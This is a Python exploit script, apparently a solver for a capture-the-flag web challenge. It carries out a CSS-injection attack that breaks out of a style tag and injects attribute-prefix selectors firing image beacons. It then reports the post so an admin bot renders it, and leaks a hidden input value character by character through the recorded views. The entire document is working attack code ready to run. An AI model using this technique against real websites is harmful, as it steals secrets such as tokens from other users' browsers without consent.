import requests, time, sys, string

BASE = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"
s = requests.Session()

def req(method, url, **kw):
    for _ in range(8):
        try:
            return s.request(method, url, timeout=15, **kw)
        except Exception as e:
            print("retry", method, url, e, flush=True)
            time.sleep(1.5)
    raise RuntimeError("giving up on " + url)

req("GET", BASE + "/")

def esc(c):
    return c.replace('\\', '\\\\').replace('"', '\\"')

def chunk_test(prefix, chars):
    r = req("POST", BASE + "/post", data={"title": "p", "body": "p"}, allow_redirects=False)
    nid = int(r.headers["Location"].rsplit("/", 1)[-1]) + 1
    rules = []
    for i, c in enumerate(chars):
        val = esc(prefix) + esc(c)
        rules.append(f'body:has(*[value^="{val}"]:not([name="id"])){{background-image:url(/px/{nid}?c={i})}}')
    css = "".join(rules)
    payload = f'/* </style><style>{css}</style><style> */ x{{color:red}}'
    r2 = req("POST", BASE + "/post", data={"title": "p", "body": "p", "css": payload}, allow_redirects=False)
    got = int(r2.headers["Location"].rsplit("/", 1)[-1])
    assert got == nid, (got, nid)
    req("POST", BASE + "/report", data={"id": got})
    time.sleep(3)
    data = req("GET", f"{BASE}/post/{got}/views").json()
    hits = []
    for e in data:
        if "?c=" in e["beacon"]:
            hits.append(chars[int(e["beacon"].split("?c=")[1])])
    return hits

def find_next(prefix, charset, chunksize=12, tries_per_chunk=3):
    for i in range(0, len(charset), chunksize):
        chunk = charset[i:i + chunksize]
        hits = []
        for attempt in range(tries_per_chunk):
            hits = chunk_test(prefix, chunk)
            if hits:
                break
        print("  chunk", chunk, "->", hits, flush=True)
        if hits:
            return hits[0]
    return None

def check_end(prefix):
    # test exact value == prefix
    r = req("POST", BASE + "/post", data={"title": "p", "body": "p"}, allow_redirects=False)
    nid = int(r.headers["Location"].rsplit("/", 1)[-1]) + 1
    sel = f'body:has(*[value="{esc(prefix)}"]:not([name="id"]))'
    css = f'{sel}{{background-image:url(/px/{nid}?c=exact)}}'
    payload = f'/* </style><style>{css}</style><style> */ x{{color:red}}'
    r2 = req("POST", BASE + "/post", data={"title": "p", "body": "p", "css": payload}, allow_redirects=False)
    got = int(r2.headers["Location"].rsplit("/", 1)[-1])
    assert got == nid
    req("POST", BASE + "/report", data={"id": got})
    time.sleep(3)
    data = req("GET", f"{BASE}/post/{got}/views").json()
    return any("?c=exact" in e["beacon"] for e in data)

FULL_CHARSET = string.ascii_letters + string.digits + "{}_-.:/,+=!?@#$%^&*()[]|~`';\" "

def main():
    prefix = sys.argv[1] if len(sys.argv) > 1 else ""
    max_iters = 120
    for it in range(max_iters):
        if check_end(prefix):
            print("COMPLETE MATCH FOUND:", repr(prefix), flush=True)
            return
        c = find_next(prefix, FULL_CHARSET)
        if c is None:
            print("STUCK at", repr(prefix), "- no next char found in full charset", flush=True)
            return
        prefix += c
        print("progress:", repr(prefix), flush=True)
    print("FINAL (max iters):", repr(prefix), flush=True)

if __name__ == "__main__":
    main()
